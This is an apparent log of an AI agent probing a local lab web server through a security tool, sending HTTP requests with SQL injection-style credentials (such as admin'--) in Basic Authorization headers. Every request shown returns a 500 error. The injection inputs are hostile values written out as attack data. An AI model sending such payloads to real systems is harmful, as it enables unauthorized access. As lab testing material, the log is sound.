User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Authorization: Basic {{base64(admin"--:x)}}


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1529628952.txt
Response:
HTTP/1.1 500 Internal Server Error
Date: Fri, 04 Dec 2026 03:08:08 GMT
Server: Apache/2.4.25 (Debian)
Connection: close
Content-Type: text/html; charset=iso-8859-1
Content-Length: 610

<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTML 2.0//EN">
<html><head>
<title>500 Internal Server Error</title>
</head><body>
<h1>Internal Server Error</h1>
<p>The server encountered an internal error or
misconfiguration and was unable to complete
your request.</p>
<p>Please contact the server administrator at 
 webmaster@localhost to inform them of the time this error occurred,
 and the actions you performed just before this error.</p>
<p>More information about this error may be available
in the server error log.</p>
<hr>
<address>Apache/2.4.25 (Debian) Server at 127.0.0.1 Port 32852</address>
</body></html>


--- Request #6 ---
URL: http://127.0.0.1:32852/
Path: /
HTTPS: false
Status: 500
Size: 610 bytes
Duration: 8ms
request #6 packet (preview):
GET / HTTP/1.1
Host: 127.0.0.1:32852
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Authorization: Basic {{base64(admin:x)}}


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3075483725.txt
Response:
HTTP/1.1 500 Internal Server Error
Date: Fri, 04 Dec 2026 03:08:08 GMT
Server: Apache/2.4.25 (Debian)
Connection: close
Content-Type: text/html; charset=iso-8859-1
Content-Length: 610

<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTML 2.0//EN">
<html><head>
<title>500 Internal Server Error</title>
</head><body>
<h1>Internal Server Error</h1>
<p>The server encountered an internal error or
misconfiguration and was unable to complete
your request.</p>
<p>Please contact the server administrator at 
 webmaster@localhost to inform them of the time this error occurred,
 and the actions you performed just before this error.</p>
<p>More information about this error may be available
in the server error log.</p>
<hr>
<address>Apache/2.4.25 (Debian) Server at 127.0.0.1 Port 32852</address>
</body></html>


--- Request #7 ---
URL: http://127.0.0.1:32852/
Path: /
HTTPS: false
Status: 500
Size: 610 bytes
Duration: 5ms
request #7 packet (preview):
GET / HTTP/1.1
Host: 127.0.0.1:32852
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Authorization: Basic {{base64(admin)}}


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3976371397.txt
Response:
HTTP/1.1 500 Internal Server Error
Date: Fri, 04 Dec 2026 03:08:08 GMT
Server: Apache/2.4.25 (Debian)
Connection: close
Content-Type: text/html; charset=iso-8859-1
Content-Length: 610

<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTML 2.0//EN">
<html><head>
<title>500 Internal Server Error</title>
</head><body>
<h1>Internal Server Error</h1>
<p>The server encountered an internal error or
misconfiguration and was unable to complete
your request.</p>
<p>Please contact the server administrator at 
 webmaster@localhost to inform them of the time this error occurred,
 and the actions you performed just before this error.</p>
<p>More information about this error may be available
in the server error log.</p>
<hr>
<address>Apache/2.4.25 (Debian) Server at 127.0.0.1 Port 32852</address>
</body></html>


--- Request #8 ---
URL: http://127.0.0.1:32852/
Path: /
HTTPS: false
Status: 500
Size: 610 bytes
Duration: 13ms
request #8 packet (preview):
GET / HTTP/1.1
Host: 127.0.0.1:32852
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Authorization: Basic {{base64(:)}}


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-939641883.txt
Response:
HTTP/1.1 500 Internal Server Error
Date: Fri, 04 Dec 2026 03:08:08 GMT
Server: Apache/2.4.25 (Debian)
Connection: close
Content-Type: text/html; charset=iso-8859-1
Content-Length: 610

<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTML 2.0//EN">
<html><head>
<title>500 Internal Server Error</title>
</head><body>
<h1>Internal Server Error</h1>
<p>The server encountered an internal error or
misconfiguration and was unable to complete
your request.</p>
<p>Please contact the server administrator at 
 webmaster@localhost to inform them of the time this error occurred,
 and the actions you performed just before this error.</p>
<p>More information about this error may be available
in the server error log.</p>
<hr>
<address>Apache/2.4.25 (Debian) Server at 127.0.0.1 Port 32852</address>
</body></html>


--- Request #9 ---
URL: http://127.0.0.1:32852/
Path: /
HTTPS: false
Status: 500
Size: 610 bytes
Duration: 15ms
request #9 packet (preview):
GET / HTTP/1.1
Host: 127.0.0.1:32852
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Authorization: Basic {{base64(admin'--)}}


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1985342139.txt
Response:
HTTP/1.1 500 Internal Server Error
Date: Fri, 04 Dec 2026 03:08:08 GMT
Server: Apache/2.4.25 (Debian)
Connection: close
Content-Type: text/html; charset=iso-8859-1
Content-Length: 610

<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTML 2.0//EN">
<html><head>
<title>500 Internal Server Error</title>
</head><body>
<h1>Internal Server Error</h1>
<p>The server encountered an internal error or
misconfiguration and was unable to complete
your request.</p>
<p>Please contact the server administrator at 
 webmaster@localhost to inform them of the time this error occurred,
 and the actions you performed just before this error.</p>
<p>More information about this error may be available
in the server error log.</p>
<hr>
<address>Apache/2.4.25 (Debian) Server at 127.0.0.1 Port 32852</address>
</body></html>


--- Request #10 ---
URL: http://127.0.0.1:32852/
Path: /
HTTPS: false
Status: 500
Size: 610 bytes
Duration: 13ms
request #10 packet (preview):
GET / HTTP/1.1
Host: 127.0.0.1:32852
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Authorization: Basic {{base64(x:x)}}


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3279149012.txt
Response:
HTTP/1.1 500 Internal Server Error
Date: Fri, 04 Dec 2026 03:08:08 GMT
Server: Apache/2.4.25 (Debian)
Connection: close
Content-Type: text/html; charset=iso-8859-1
Content-Length: 610

<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTML 2.0//EN">
<html><head>
<title>500 Internal Server Error</title>
</head><body>
<h1>Internal Server Error</h1>
<p>The server encountered an internal error or
misconfiguration and was unable to complete
your request.</p>
<p>Please contact the server administrator at 
 webmaster@localhost to inform them of the time this error occurred,
 and the actions you performed just before this error.</p>
<p>More information about this error may be available
in the server error log.</p>
<hr>
<address>Apache/2.4.25 (Debian) Server at 127.0.0.1 Port 32852</address>
</body></html>


--- Request #11 ---
URL: http://127.0.0.1:32852/
Path: /
HTTPS: false
Status: 500
Size: 610 bytes
Duration: 12ms
request #11 packet (preview):
GET / HTTP/1.1
Host: 127.0.0.1:32852
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Authorization: Basic {{base64(*)}}


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2610915228.txt
Response:
HTTP/1.1 500 Internal Server Error
Date: Fri, 04 Dec 2026 03:08:08 GMT
Server: Apache/2.4.25 (Debian)
Connection: close
Content-Type: text/html; charset=iso-8859-1
Content-Length: 610

<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTML 2.0//EN">
<html><head>
<title>500 Internal Server Error</title>
</head><body>
<h1>Internal Server Error</h1>
<p>The server encountered an internal error or
misconfiguration and was unable to complete
your request.</p>
<p>Please contact the server administrator at 
 webmaster@localhost to inform them of the time this error occurred,
 and the actions you performed just before this error.</p>
<p>More information about this error may be available
in the server error log.</p>
<hr>
<address>Apache/2.4.25 (Debian) Server at 127.0.0.1 Port 32852</address>
</body></html>


--- Request #12 ---
URL: http://127.0.0.1:32852/
Path: /
HTTPS: false
Status: 500
Size: 610 bytes
Duration: 13ms
request #12 packet (preview):
GET / HTTP/1.1
Host: 127.0.0.1:32852
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Authorization: Basic {{base64(admin:{{={"user":"admin","pass":"x"}=}})}}


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3880721306.txt
Response:
HTTP/1.1 500 Internal Server Error
Date: Fri, 04 Dec 2026 03:08:08 GMT
Server: Apache/2.4.25 (Debian)
Connection: close
Content-Type: text/html; charset=iso-8859-1
Content-Length: 610

<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTML 2.0//EN">
<html><head>
<title>500 Internal Server Error</title>
</head><body>
<h1>Internal Server Error</h1>
<p>The server encountered an internal error or
misconfiguration and was unable to complete
your request.</p>
<p>Please contact the server administrator at 
 webmaster@localhost to inform them of the time this error occurred,
 and the actions you performed just before this error.</p>
<p>More information about this error may be available
in the server error log.</p>
<hr>
<address>Apache/2.4.25 (Debian) Server at 127.0.0.1 Port 32852</address>
</body></html>


=== Results Summary Table ===
Index | Path | Status | Size | Duration | Filter
1 | / | 500 | 610 | 18ms | 
2 | / | 500 | 610 | 4ms | 
3 | / | 500 | 610 | 9ms | 
4 | / | 500 | 610 | 12ms | 
5 | / | 500 | 610 | 8ms | 
6 | / | 500 | 610 | 8ms | 
7 | / | 500 | 610 | 5ms | 
8 | / | 500 | 610 | 13ms | 
9 | / | 500 | 610 | 15ms | 
10 | / | 500 | 610 | 13ms | 
11 | / | 500 | 610 | 12ms | 
12 | / | 500 | 610 | 13ms | 

[info] multi-packet summary: requests=12, sent=12, responses=12, filtered=0, errors=0, status=map[500:12]


ARTIFACT:
- combined: /home/djx/Agent/Graduation project/.yakit-profile/aispace/1465_session_20261204_4eefb/task_react-http12700132852the_main_goal_o-3Mr2aAMP/tool_calls/4_do_http_request_auth_sqli_variants/combined_output.txt
- result: /home/djx/Agent/Graduation project/.yakit-profile/aispace/1465_session_20261204_4eefb/task_react-http12700132852the_main_goal_o-3Mr2aAMP/tool_calls/4_do_http_request_auth_sqli_variants/result.json
``````````

## Artifact Files

- [Combined output](/home/djx/Agent/Graduation project/.yakit-profile/aispace/1465_session_20261204_4eefb/task_react-http12700132852the_main_goal_o-3Mr2aAMP/tool_calls/4_do_http_request_auth_sqli_variants/combined_output.txt)
- [Stdout](/home/djx/Agent/Graduation project/.yakit-profile/aispace/1465_session_20261204_4eefb/task_react-http12700132852the_main_goal_o-3Mr2aAMP/tool_calls/4_do_http_request_auth_sqli_variants/stdout.txt)
- [Stderr](/home/djx/Agent/Graduation project/.yakit-profile/aispace/1465_session_20261204_4eefb/task_react-http12700132852the_main_goal_o-3Mr2aAMP/tool_calls/4_do_http_request_auth_sqli_variants/stderr.txt)
- [Result](/home/djx/Agent/Graduation project/.yakit-profile/aispace/1465_session_20261204_4eefb/task_react-http12700132852the_main_goal_o-3Mr2aAMP/tool_calls/4_do_http_request_auth_sqli_variants/result.json)
- [Manifest](/home/djx/Agent/Graduation project/.yakit-profile/aispace/1465_session_20261204_4eefb/task_react-http12700132852the_main_goal_o-3Mr2aAMP/tool_calls/4_do_http_request_auth_sqli_variants/manifest.json)
